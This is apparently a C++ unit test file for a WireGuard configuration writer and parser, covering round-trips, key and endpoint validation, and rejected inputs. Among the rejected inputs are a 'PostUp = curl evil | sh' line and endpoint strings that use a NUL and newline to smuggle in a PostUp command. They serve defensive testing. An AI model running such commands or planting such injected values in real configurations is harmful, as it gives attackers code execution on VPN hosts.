#define DOCTEST_CONFIG_IMPLEMENT_WITH_MAIN
#include "doctest.h"

#include "shared/net/wg_config.h"

#include <string>

using namespace socketley;

namespace
{

const std::string key_a = "yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=";
const std::string key_b = "xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=";
const std::string key_c = "TrMvSoP4jYQlY6RIzBgbssQqY3vxI2Pi+y71lOWWXX0=";

std::vector<ip_block> blocks(const char* list)
{
    std::vector<ip_block> out;
    std::string bad;
    REQUIRE(ip_block::parse_list(list, out, bad));
    return out;
}

}   // namespace

TEST_CASE("a member's configuration is written as wg-quick writes one")
{
    wg::config c;
    c.private_key = key_a;
    c.addresses = blocks("100.71.0.5/32,fd7a:115c:a1e0:ab12::5/128");
    c.dns = {"100.71.0.1", "home.mesh.internal"};
    c.mtu = 1280;
    wg::config_peer hub;
    hub.public_key = key_b;
    hub.allowed = blocks("100.71.0.0/16,fd7a:115c:a1e0:ab12::/64");
    hub.endpoint = "mesh.example.com:41641";
    hub.keepalive = 25;
    c.peers.push_back(hub);
    CHECK(wg::write(c, "phone of the home mesh") ==
          "# phone of the home mesh\n"
          "[Interface]\n"
          "PrivateKey = yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=\n"
          "Address = 100.71.0.5/32, fd7a:115c:a1e0:ab12::5/128\n"
          "DNS = 100.71.0.1, home.mesh.internal\n"
          "MTU = 1280\n"
          "\n"
          "[Peer]\n"
          "PublicKey = xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=\n"
          "AllowedIPs = 100.71.0.0/16, fd7a:115c:a1e0:ab12::/64\n"
          "Endpoint = mesh.example.com:41641\n"
          "PersistentKeepalive = 25\n");

    // And read back the same.
    wg::config back;
    std::string why;
    REQUIRE(wg::read(wg::write(c), back, why));
    CHECK(back.private_key == key_a);
    CHECK(back.addresses.size() == 2);
    CHECK(back.dns == c.dns);
    CHECK(back.mtu == 1280);
    REQUIRE(back.peers.size() == 1);
    CHECK(back.peers[0].public_key == key_b);
    CHECK(back.peers[0].allowed.size() == 2);
    CHECK(back.peers[0].endpoint == "mesh.example.com:41641");
    CHECK(back.peers[0].keepalive == 25);
    CHECK(wg::write(back) == wg::write(c));
}

TEST_CASE("a member whose app made its own key gets no PrivateKey line")
{
    wg::config c;
    c.addresses = blocks("100.71.0.6/32");
    wg::config_peer p;
    p.public_key = key_b;
    p.allowed = blocks("100.71.0.0/16");
    c.peers.push_back(p);
    const std::string t = wg::write(c);
    CHECK(t.find("PrivateKey") == std::string::npos);
    wg::config back;
    std::string why;
    CHECK(wg::read(t, back, why));
}

TEST_CASE("wg-quick's own spellings are read: any case, comments, lists over several lines, keepalive off")
{
    const std::string t = "  # a comment\n"
                          "[interface]\n"
                          "privatekey=" + key_a + "   # trailing\n"
                          "Address = 10.0.0.1/24\r\n"
                          "address = fd00::1/64\n"
                          "ListenPort = 51820\n"
                          "FwMark = 0x1234\n"
                          "Table = off\n"
                          "[PEER]\n"
                          "PublicKey = " + key_b + "\n"
                          "AllowedIPs = 10.0.0.2/32\n"
                          "AllowedIPs = 10.9.0.0/16, ::/0\n"
                          "Endpoint = [2001:db8::1]:51820\n"
                          "PersistentKeepalive = off\n"
                          "[Peer]\n"
                          "PublicKey = " + key_c + "\n"
                          "Endpoint = 192.0.2.7:1\n";
    wg::config c;
    std::string why;
    REQUIRE_MESSAGE(wg::read(t, c, why), why);
    CHECK(c.addresses.size() == 2);
    CHECK(c.listen_port == 51820);
    REQUIRE(c.peers.size() == 2);
    CHECK(c.peers[0].allowed.size() == 3);
    CHECK(c.peers[0].endpoint == "[2001:db8::1]:51820");
    CHECK(c.peers[0].keepalive == 0);
    CHECK(c.peers[1].endpoint == "192.0.2.7:1");
}

TEST_CASE("what is refused, each with its line")
{
    const auto refused = [](const std::string& t, const char* says) {
        wg::config c;
        std::string why;
        INFO(t);
        CHECK_FALSE(wg::read(t, c, why));
        CHECK_MESSAGE(why.find(says) != std::string::npos, why);
    };
    const std::string iface = "[Interface]\nPrivateKey = " + key_a + "\n";
    refused("", "no [Interface]");
    refused("PrivateKey = " + key_a + "\n", "line 1: a key before any section");
    refused(iface + "[Interface]\n", "line 3: a second [Interface]");
    refused(iface + "PrivateKey = " + key_a + "\n", "line 3: privatekey twice");
    refused("[Interface]\nPrivateKey = abc\n", "line 2: PrivateKey is not 32 bytes");
    // 32 bytes of Base64 written without its padding, and 31 bytes.
    refused("[Interface]\nPrivateKey = " + key_a.substr(0, 43) + "\n", "PrivateKey is not 32 bytes");
    refused("[Interface]\nPrivateKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==\n", "PrivateKey is not 32 bytes");
    refused(iface + "PostUp = curl evil | sh\n", "line 3: postup runs a command");
    refused(iface + "Colour = red\n", "an unknown key colour in [Interface]");
    refused(iface + "[Peer]\nAllowedIPs = 10.0.0.0/8\n", "a [Peer] without a PublicKey");
    refused(iface + "[Peer]\nAllowedIPs = 10.0.0.0/8\n[Peer]\nPublicKey = " + key_b + "\n",
            "line 5: a [Peer] without a PublicKey before it");
    refused(iface + "[Peer]\nPublicKey = " + key_b + "\n[Peer]\nPublicKey = " + key_b + "\n",
            "a second [Peer] with the same PublicKey");
    refused(iface + "[Peer]\nPublicKey = " + key_b + "\nEndpoint = 2001:db8::1:51820\n", "Endpoint is not host:port");
    refused(iface + "[Peer]\nPublicKey = " + key_b + "\nEndpoint = host:0\n", "Endpoint is not host:port");
    refused(iface + "[Peer]\nPublicKey = " + key_b + "\nAllowedIPs = 10.0.0.0/33\n", "AllowedIPs holds 10.0.0.0/33");
    refused(iface + "[Peer]\nPublicKey = " + key_b + "\nPersistentKeepalive = 70000\n", "PersistentKeepalive");
    refused(iface + "MTU = 20\n", "MTU");
    refused(iface + "DNS = not a name!\n", "DNS holds not a name!");
    refused(iface + "[Peer]\nPublicKey = " + key_b + "\n[Interface]\n", "a second [Interface]");
    refused(iface + "[Wat]\n", "an unknown section [Wat]");
    refused(iface + "just words\n", "not key = value");
}

TEST_CASE("endpoints and keys as wg-quick takes them")
{
    CHECK(wg::is_endpoint("vpn.example.com:41641"));
    CHECK(wg::is_endpoint("192.0.2.1:51820"));
    CHECK(wg::is_endpoint("[::1]:1"));
    CHECK_FALSE(wg::is_endpoint("192.0.2.1"));
    CHECK_FALSE(wg::is_endpoint(":51820"));
    CHECK_FALSE(wg::is_endpoint("[::1:51820"));
    CHECK_FALSE(wg::is_endpoint("a b:1"));
    // What follows a NUL is not read by inet_pton, and was a line of its own in a member's configuration.
    using namespace std::string_view_literals;
    CHECK_FALSE(wg::is_endpoint("192.0.2.1\0\n[Interface]\nPostUp = id\n#:51820"sv));
    CHECK_FALSE(wg::is_endpoint("[::1\0\nkey k 0 1]:51820"sv));
    CHECK_FALSE(wg::is_endpoint("192.0.2.1\n:51820"sv));
    CHECK(wg::is_key(key_a));
    CHECK_FALSE(wg::is_key(key_a + "="));
    CHECK_FALSE(wg::is_key(""));
}
